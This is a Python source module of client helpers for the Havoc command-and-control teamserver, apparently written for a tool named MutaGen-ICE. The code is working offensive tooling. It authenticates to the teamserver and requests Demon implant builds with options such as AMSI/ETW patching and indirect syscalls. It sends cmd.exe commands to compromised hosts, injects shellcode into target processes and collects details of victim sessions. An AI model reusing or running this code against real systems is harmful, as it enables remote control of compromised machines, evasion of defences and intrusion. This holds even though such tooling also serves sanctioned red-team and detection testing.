"""Havoc teamserver WebSocket protocol helpers.

This module has no MutaGen-ICE imports so it can be shared by the callback
plugin (``callback.py``) and the standalone build tool (``agent_compile.py``).
It implements the subset of Havoc's package protocol needed to authenticate,
observe Demon sessions and request a payload build. The transport uses the
``websockets`` sync client for Havoc's wss:// teamserver endpoint.

Havoc package format (see ``client/src/Havoc/Packager.cc``)::

    {
      "Head": {"Event": 0x1, "User": "...", "Time": "...", "OneTime": ""},
      "Body": {"SubEvent": 0x3, "Info": {"User": "...", "Password": "<sha3-256 hex>"}}
    }
"""

from __future__ import annotations

import base64
import hashlib
import json
import re
import secrets
import shlex
import ssl
import time
from dataclasses import dataclass
from typing import Any
from urllib.parse import urlsplit

from websockets.exceptions import (
    ConnectionClosed,
    InvalidHandshake,
    WebSocketException,
)
from websockets.sync.client import ClientConnection, connect as ws_connect


# ---------------------------------------------------------------------------
# Protocol constants (match teamserver/pkg/packager/types.go and Packager.cc)
# ---------------------------------------------------------------------------

EVENT_INIT_CONNECTION = 0x1
INIT_SUCCESS = 0x1
INIT_ERROR = 0x2
INIT_LOGIN = 0x3

EVENT_LISTENER = 0x2
LISTENER_ADD = 0x1
LISTENER_EDIT = 0x2
LISTENER_REMOVE = 0x3
LISTENER_MARK = 0x4
LISTENER_ERROR = 0x5

EVENT_CHAT = 0x4
EVENT_GATE = 0x5
GATE_STAGELESS = 0x2

EVENT_SESSION = 0x7
SESSION_NEW = 0x1
SESSION_REMOVE = 0x2
SESSION_SEND_COMMAND = 0x3
SESSION_RECEIVE_COMMAND = 0x4
SESSION_MARK_AS_DEAD = 0x5

EVENT_SERVICE = 0x9
EVENT_TEAMSERVER = 0x10
TEAMSERVER_PROFILE = 0x2

# Demon command IDs (teamserver/pkg/agent/commands.go and Packager.cc).
COMMAND_ID_PROC = 0x1010
PROC_COMMAND_CREATE = 0x4
PROC_COMMAND_GREP = 0x3
COMMAND_ID_INJECT_SHELLCODE = 24
COMMAND_ID_CONSOLE_MESSAGE = 0x80
SHELL_PROGRAM = r"c:\windows\system32\cmd.exe"


class HavocError(RuntimeError):
    """Base error for the Havoc protocol/WebSocket client."""


class HavocConnectionError(HavocError):
    """The connection to the teamserver failed or was closed."""


class HavocProtocolError(HavocError):
    """The teamserver sent an invalid frame or package."""


class HavocConnectionClosed(HavocConnectionError):
    """The teamserver closed the WebSocket connection."""


# ---------------------------------------------------------------------------
# Package helpers
# ---------------------------------------------------------------------------


def now_string() -> str:
    """Timestamp format used by the Havoc client (DD/MM/YYYY HH:MM:SS)."""
    return time.strftime("%d/%m/%Y %H:%M:%S", time.localtime())


def make_package(
    event: int,
    sub_event: int,
    info: dict[str, Any],
    user: str = "",
    one_time: str = "",
) -> dict[str, Any]:
    return {
        "Head": {
            "Event": int(event),
            "User": str(user),
            "Time": now_string(),
            "OneTime": str(one_time),
        },
        "Body": {
            "SubEvent": int(sub_event),
            "Info": info,
        },
    }


def password_hash(password: str) -> str:
    return hashlib.sha3_256(password.encode("utf-8")).hexdigest()


def make_login_package(username: str, password: str) -> dict[str, Any]:
    return make_package(
        EVENT_INIT_CONNECTION,
        INIT_LOGIN,
        {"User": str(username), "Password": password_hash(str(password))},
        user=str(username),
    )


def make_build_package(
    username: str,
    listener: str,
    config: dict[str, Any],
    arch: str = "x64",
    payload_format: str = "Windows Exe",
    agent_type: str = "Demon",
) -> dict[str, Any]:
    """Request a stageless Demon build from the teamserver."""
    return make_package(
        EVENT_GATE,
        GATE_STAGELESS,
        {
            "AgentType": str(agent_type),
            "Listener": str(listener),
            "Arch": str(arch),
            "Format": str(payload_format),
            "Config": json.dumps(config),
        },
        user=str(username),
        one_time="true",
    )


def make_task_id() -> str:
    """Return an 8-character uppercase hex task ID, as Havoc's client generates."""
    return secrets.token_hex(4).upper()


def parse_shell_command(command_line: str) -> tuple[str, str]:
    """Validate a Havoc ``shell <command...>`` line.

    Returns the normalized command line and the command passed to ``cmd.exe``.
    """
    parsed = parse_havoc_command(command_line)
    if parsed["verb"] != "shell":
        raise ValueError(
            f"unsupported Havoc scenario command {parsed['verb_raw']!r}; supported: shell"
        )
    return parsed["line"], parsed["command"]


def parse_havoc_command(command_line: str) -> dict[str, Any]:
    """Parse a Havoc console scenario command line.

    Supports ``shell <command...>`` and
    ``shellcode inject {x64|x86} <pid|process-name> <shellcode-file>``.
    """
    line = str(command_line).strip()
    if not line:
        raise ValueError("empty Havoc scenario command")
    parts = line.split(None, 1)
    verb_raw = parts[0]
    verb = verb_raw.lower()
    if verb == "shell":
        if len(parts) < 2 or not parts[1].strip():
            raise ValueError("Havoc 'shell' requires a command argument")
        return {
            "verb": "shell",
            "verb_raw": verb_raw,
            "line": line,
            "command": parts[1].strip(),
        }
    if verb == "shellcode":
        try:
            tokens = shlex.split(line)
        except ValueError as exc:
            raise ValueError(f"invalid Havoc shellcode command line: {exc}") from exc
        if len(tokens) < 2:
            raise ValueError(
                "Havoc 'shellcode' requires a subcommand "
                "(usage: shellcode inject {x64|x86} <pid|process-name> <file>)"
            )
        action = tokens[1].lower()
        if action != "inject":
            raise ValueError(
                f"unsupported Havoc shellcode subcommand {tokens[1]!r}; supported: inject"
            )
        if len(tokens) < 5:
            raise ValueError(
                "Havoc shellcode inject usage: "
                "shellcode inject {x64|x86} <pid|process-name> <shellcode-file>"
            )
        arch = tokens[2].lower()
        if arch not in {"x64", "x86"}:
            raise ValueError(
                f"Havoc shellcode inject arch must be x64 or x86 (got {tokens[2]!r})"
            )
        target = tokens[3]
        if not target.strip():
            raise ValueError("Havoc shellcode inject requires a target PID or process name")
        path = " ".join(tokens[4:]).strip()
        if not path:
            raise ValueError("Havoc shellcode inject requires a shellcode file")
        return {
            "verb": "shellcode",
            "verb_raw": verb_raw,
            "action": "inject",
            "arch": arch,
            "target": target,
            "path": path,
            "line": line,
        }
    raise ValueError(
        f"unsupported Havoc scenario command {verb_raw!r}; supported: shell, shellcode inject"
    )


def make_shell_command_package(
    username: str,
    demon_id: str,
    command_line: str,
    task_id: str | None = None,
) -> dict[str, Any]:
    """Build the ``Session.SendCommand`` package for a Demon ``shell`` command.

    Mirrors the Havoc client's ``shell`` handler: spawn ``cmd.exe /c <args>``
    through the ``proc create`` command with output piped back to the agent.
    """
    line, shell_command = parse_shell_command(command_line)
    task_id = str(task_id) if task_id is not None else make_task_id()
    encoded_args = base64.b64encode(("/c " + shell_command).encode("utf-8")).decode("ascii")
    proc_args = f"0;FALSE;TRUE;{SHELL_PROGRAM};{encoded_args}"
    return make_package(
        EVENT_SESSION,
        SESSION_SEND_COMMAND,
        {
            "TaskID": task_id,
            "CommandLine": line,
            "DemonID": str(demon_id),
            "CommandID": str(COMMAND_ID_PROC),
            "ProcCommand": str(PROC_COMMAND_CREATE),
            "Args": proc_args,
        },
        user=str(username),
    )


def make_proc_grep_package(
    username: str,
    demon_id: str,
    process_name: str,
    task_id: str | None = None,
) -> dict[str, Any]:
    """Build the ``Session.SendCommand`` package for ``proc grep <name>``."""
    name = str(process_name).strip()
    if not name:
        raise ValueError("Havoc proc grep requires a process name")
    task_id = str(task_id) if task_id is not None else make_task_id()
    return make_package(
        EVENT_SESSION,
        SESSION_SEND_COMMAND,
        {
            "TaskID": task_id,
            "CommandLine": f"proc grep {name}",
            "DemonID": str(demon_id),
            "CommandID": str(COMMAND_ID_PROC),
            "ProcCommand": str(PROC_COMMAND_GREP),
            "Args": name,
        },
        user=str(username),
    )


def make_shellcode_inject_package(
    username: str,
    demon_id: str,
    arch: str,
    pid: int | str,
    shellcode: bytes,
    command_line: str,
    task_id: str | None = None,
    technique: str = "default",
) -> dict[str, Any]:
    """Build the ``Session.SendCommand`` package for ``shellcode inject``."""
    arch_value = str(arch).strip().lower()
    if arch_value not in {"x64", "x86"}:
        raise ValueError("Havoc shellcode inject arch must be x64 or x86")
    try:
        pid_int = int(str(pid), 10)
    except ValueError as exc:
        raise ValueError(f"Havoc shellcode inject PID is not an integer: {pid!r}") from exc
    if pid_int <= 0:
        raise ValueError(f"Havoc shellcode inject PID must be positive: {pid_int}")
    data = bytes(shellcode)
    if not data:
        raise ValueError("Havoc shellcode inject requires non-empty shellcode bytes")
    task_id = str(task_id) if task_id is not None else make_task_id()
    return make_package(
        EVENT_SESSION,
        SESSION_SEND_COMMAND,
        {
            "TaskID": task_id,
            "DemonID": str(demon_id),
            "CommandLine": str(command_line),
            "CommandID": str(COMMAND_ID_INJECT_SHELLCODE),
            "Way": "Inject",
            "Technique": str(technique),
            "Binary": base64.b64encode(data).decode("ascii"),
            "Arguments": "",
            "PID": str(pid_int),
            "Arch": arch_value,
        },
        user=str(username),
    )


def parse_proc_grep_output(text: str) -> list[dict[str, Any]]:
    """Parse teamserver ``proc grep`` output into process records."""
    pattern = re.compile(
        r"Process Name\s*:\s*(?P<name>[^\r\n]*?)\s*\r?\n\s*"
        r"Process ID\s*:\s*(?P<pid>\d+)\s*\r?\n\s*"
        r"Parent PID\s*:\s*(?P<ppid>\d+)\s*\r?\n\s*"
        r"Process User\s*:\s*(?P<user>[^\r\n]*?)\s*\r?\n\s*"
        r"Process Arch\s*:\s*(?P<arch>[^\r\n]*?)(?:\r?\n|$)"
    )
    entries: list[dict[str, Any]] = []
    for match in pattern.finditer(str(text)):
        entries.append({
            "name": match.group("name").strip(),
            "pid": int(match.group("pid")),
            "ppid": int(match.group("ppid")),
            "user": match.group("user").strip(),
            "arch": match.group("arch").strip(),
        })
    return entries


def decode_console_message(info: dict[str, Any]) -> dict[str, Any] | None:
    """Decode a ``Session.Output`` package's base64 JSON console payload."""
    raw = info.get("Output")
    if not isinstance(raw, str) or not raw:
        return None
    try:
        data = base64.b64decode(raw)
    except (ValueError, TypeError):
        return None
    text = data.decode("utf-8", errors="replace")
    try:
        payload = json.loads(text)
    except ValueError:
        return {"Output": text}
    if isinstance(payload, dict):
        return payload
    if payload is None:
        return {}
    return {"Output": str(payload)}


_FORMAT_ALIASES = {
    "exe": "Windows Exe",
    "windows exe": "Windows Exe",
    "service": "Windows Service Exe",
    "service exe": "Windows Service Exe",
    "windows service exe": "Windows Service Exe",
    "dll": "Windows Dll",
    "windows dll": "Windows Dll",
    "reflective dll": "Windows Reflective Dll",
    "windows reflective dll": "Windows Reflective Dll",
    "shellcode": "Windows Shellcode",
    "bin": "Windows Shellcode",
    "raw binary": "Windows Shellcode",
    "windows shellcode": "Windows Shellcode",
}

VALID_FORMATS = (
    "Windows Exe",
    "Windows Service Exe",
    "Windows Dll",
    "Windows Reflective Dll",
    "Windows Shellcode",
)


def normalize_format(value: str) -> str:
    key = str(value).strip().lower()
    normalized = _FORMAT_ALIASES.get(key)
    if not normalized:
        raise ValueError(
            "format must be one of: " + ", ".join(VALID_FORMATS) + f" (got {value!r})"
        )
    return normalized


def default_demon_config(
    *,
    sleep: int = 2,
    jitter: int = 0,
    indirect_syscall: bool = False,
    sleep_technique: str = "WaitForSingleObjectEx",
    sleep_jmp_gadget: str = "None",
    stack_duplication: bool = False,
    proxy_loading: str = "None (LdrLoadDll)",
    amsi_etw_patch: str = "None",
    alloc: str = "Native/Syscall",
    execute: str = "Native/Syscall",
    spawn64: str = r"C:\Windows\System32\notepad.exe",
    spawn32: str = r"C:\Windows\SysWOW64\notepad.exe",
    service_name: str | None = None,
) -> dict[str, Any]:
    """Build the config object the Havoc client's payload dialog sends."""
    config: dict[str, Any] = {
        "Sleep": str(sleep),
        "Jitter": str(jitter),
        "Indirect Syscall": bool(indirect_syscall),
        "Sleep Technique": str(sleep_technique),
        "Sleep Jmp Gadget": str(sleep_jmp_gadget),
        "Stack Duplication": bool(stack_duplication),
        "Proxy Loading": str(proxy_loading),
        "Amsi/Etw Patch": str(amsi_etw_patch),
        "Injection": {
            "Alloc": str(alloc),
            "Execute": str(execute),
            "Spawn64": str(spawn64),
            "Spawn32": str(spawn32),
        },
    }
    if service_name is not None:
        config["Service Name"] = str(service_name)
    return config


def merge_config(base: dict[str, Any], overrides: dict[str, Any]) -> dict[str, Any]:
    merged = dict(base)
    for key, value in overrides.items():
        if isinstance(value, dict) and isinstance(merged.get(key), dict):
            merged[key] = {**merged[key], **value}
        else:
            merged[key] = value
    return merged


def packet_event(package: Any) -> tuple[int | None, int | None, dict[str, Any]]:
    if not isinstance(package, dict):
        return None, None, {}
    head = package.get("Head")
    body = package.get("Body")
    if not isinstance(head, dict) or not isinstance(body, dict):
        return None, None, {}
    event = head.get("Event")
    sub_event = body.get("SubEvent")
    info = body.get("Info")
    if not isinstance(info, dict):
        info = {}
    try:
        event_int = int(event) if event is not None else None
    except (TypeError, ValueError):
        event_int = None
    try:
        sub_int = int(sub_event) if sub_event is not None else None
    except (TypeError, ValueError):
        sub_int = None
    return event_int, sub_int, info


def is_active_session(info: dict[str, Any]) -> bool:
    value = info.get("Active", info.get("active", True))
    if isinstance(value, bool):
        return value
    if isinstance(value, str):
        return value.strip().lower() not in {"false", "0", "no", "dead", "offline"}
    if isinstance(value, (int, float)):
        return bool(value)
    return True


def _pick(info: dict[str, Any], *keys: str) -> Any:
    for key in keys:
        if key in info and info[key] is not None:
            return info[key]
    return None


def summarize_session(info: dict[str, Any]) -> dict[str, Any]:
    """Return a safe Demon session summary (never exposes AES key/IV)."""
    if not isinstance(info, dict):
        return {}
    raw_id = _pick(info, "NameID", "AgentID", "id")
    if raw_id is None:
        return {}
    out: dict[str, Any] = {"id": str(raw_id)}
    mapping = {
        "name": ("NameID", "AgentID", "id"),
        "computer": ("Hostname", "hostname", "computer"),
        "username": ("Username", "username", "user"),
        "domain": ("DomainName", "domain"),
        "process": ("ProcessName", "process", "process_name"),
        "process_path": ("ProcessPath", "process_path"),
        "pid": ("ProcessPID", "pid"),
        "ppid": ("ProcessPPID", "ppid"),
        "arch": ("ProcessArch", "arch", "architecture"),
        "os_desc": ("OSVersion", "os", "os_desc"),
        "os_arch": ("OSArch", "os_arch"),
        "os_build": ("OSBuild", "os_build"),
        "elevated": ("Elevated", "elevated"),
        "listener": ("Listener", "listener"),
        "magic_value": ("MagicValue", "magic_value"),
        "external_ip": ("ExternalIP", "external_ip"),
        "internal_ip": ("InternalIP", "internal_ip"),
        "sleep_delay": ("SleepDelay", "sleep_delay"),
        "sleep_jitter": ("SleepJitter", "sleep_jitter"),
        "kill_date": ("KillDate", "kill_date"),
        "working_hours": ("WorkingHours", "working_hours"),
        "first_callin": ("FirstCallIn", "first_callin"),
        "last_callin": ("LastCallIn", "last_callin"),
        "active": ("Active", "active"),
    }
    for name, keys in mapping.items():
        value = _pick(info, *keys)
        if value is not None:
            if name == "active":
                value = is_active_session(info)
            out[name] = value
    return out


# ---------------------------------------------------------------------------
# WebSocket client (RFC 6455 via the ``websockets`` sync client)
# ---------------------------------------------------------------------------


@dataclass
class HavocWebSocket:
    """Blocking WebSocket client for Havoc's wss://host:port/havoc/ endpoint."""

    url: str
    verify_tls: bool = False
    timeout: float = 10.0

    def __post_init__(self) -> None:
        self._conn: ClientConnection | None = None

    # -- connection lifecycle -------------------------------------------------

    @staticmethod
    def build_url(host: str, port: int, path: str = "/havoc/", secure: bool = True) -> str:
        scheme = "wss" if secure else "ws"
        if not path.startswith("/"):
            path = "/" + path
        return f"{scheme}://{host}:{int(port)}{path}"

    def _normalize_url(self) -> str:
        parsed = urlsplit(self.url)
        scheme = parsed.scheme.lower()
        if scheme in ("https", "http"):
            parsed = parsed._replace(scheme="wss" if scheme == "https" else "ws")
            scheme = parsed.scheme
        if scheme not in ("wss", "ws"):
            raise HavocConnectionError(
                f"unsupported Havoc URL scheme {parsed.scheme!r}; use ws:// or wss://"
            )
        if not parsed.hostname:
            raise HavocConnectionError(f"invalid Havoc URL: {self.url!r}")
        if not parsed.path:
            parsed = parsed._replace(path="/havoc/")
        return parsed.geturl()

    def _ssl_context(self, uri: str) -> ssl.SSLContext | None:
        if not uri.lower().startswith("wss://"):
            return None
        context = ssl.create_default_context()
        if not self.verify_tls:
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
        return context

    def connect(self) -> "HavocWebSocket":
        self.close()
        try:
            uri = self._normalize_url()
        except ValueError as exc:
            raise HavocConnectionError(f"invalid Havoc URL {self.url!r}: {exc}") from exc

        timeout = max(float(self.timeout), 0.05)
        try:
            self._conn = ws_connect(
                uri,
                ssl=self._ssl_context(uri),
                open_timeout=timeout,
                close_timeout=min(timeout, 1.0),
                ping_interval=None,
                ping_timeout=None,
                compression=None,
                max_size=None,
                proxy=None,
                user_agent_header="mutagen-ice/1.0",
            )
        except InvalidHandshake as exc:
            raise HavocConnectionError(
                f"Havoc WebSocket handshake failed at {self.url}: {exc}"
            ) from exc
        except TimeoutError as exc:
            raise HavocConnectionError(
                f"timed out connecting to Havoc teamserver at {self.url}"
            ) from exc
        except (OSError, ssl.SSLError, WebSocketException, ValueError) as exc:
            raise HavocConnectionError(
                f"cannot connect to Havoc teamserver at {self.url}: {exc}"
            ) from exc
        return self

    def close(self) -> None:
        conn = self._conn
        self._conn = None
        if conn is None:
            return
        try:
            conn.close()
        except Exception:
            try:
                conn.socket.close()
            except Exception:
                pass

    def __enter__(self) -> "HavocWebSocket":
        return self.connect()

    def __exit__(self, *exc: Any) -> None:
        self.close()

    @property
    def connected(self) -> bool:
        return self._conn is not None

    # -- messages -------------------------------------------------------------

    def _connection(self, *, closed_error: type[HavocError]) -> ClientConnection:
        conn = self._conn
        if conn is None:
            raise closed_error("WebSocket is not connected")
        return conn

    def send_binary(self, payload: bytes) -> None:
        conn = self._connection(closed_error=HavocConnectionError)
        try:
            conn.send(bytes(payload))
        except ConnectionClosed as exc:
            self._conn = None
            raise HavocConnectionClosed(
                f"failed to send WebSocket frame: {exc}"
            ) from exc
        except (OSError, WebSocketException, TimeoutError) as exc:
            self._conn = None
            raise HavocConnectionError(
                f"failed to send WebSocket frame: {exc}"
            ) from exc

    def send_json(self, package: Any) -> None:
        data = json.dumps(package, separators=(",", ":")).encode("utf-8")
        self.send_binary(data)

    def recv_binary(self, timeout: float | None = None) -> bytes | None:
        """Receive one complete binary/text message payload, or None on timeout."""
        conn = self._connection(closed_error=HavocConnectionClosed)
        wait = self.timeout if timeout is None else float(timeout)
        wait = max(wait, 0.0)
        try:
            payload = conn.recv(timeout=wait)
        except TimeoutError:
            return None
        except ConnectionClosed as exc:
            self._conn = None
            rcvd = getattr(exc, "rcvd", None)
            reason = getattr(rcvd, "reason", "") if rcvd is not None else ""
            raise HavocConnectionClosed(
                "Havoc teamserver closed the WebSocket connection"
                + (f": {reason}" if reason else "")
            ) from exc
        except (OSError, WebSocketException) as exc:
            self._conn = None
            raise HavocConnectionClosed(f"WebSocket receive failed: {exc}") from exc
        if isinstance(payload, str):
            return payload.encode("utf-8")
        return bytes(payload)

    def recv_json(self, timeout: float | None = None) -> Any | None:
        payload = self.recv_binary(timeout)
        if payload is None:
            return None
        try:
            text = payload.decode("utf-8")
            return json.loads(text)
        except (UnicodeDecodeError, ValueError) as exc:
            raise HavocProtocolError(f"teamserver sent invalid JSON: {exc}") from exc
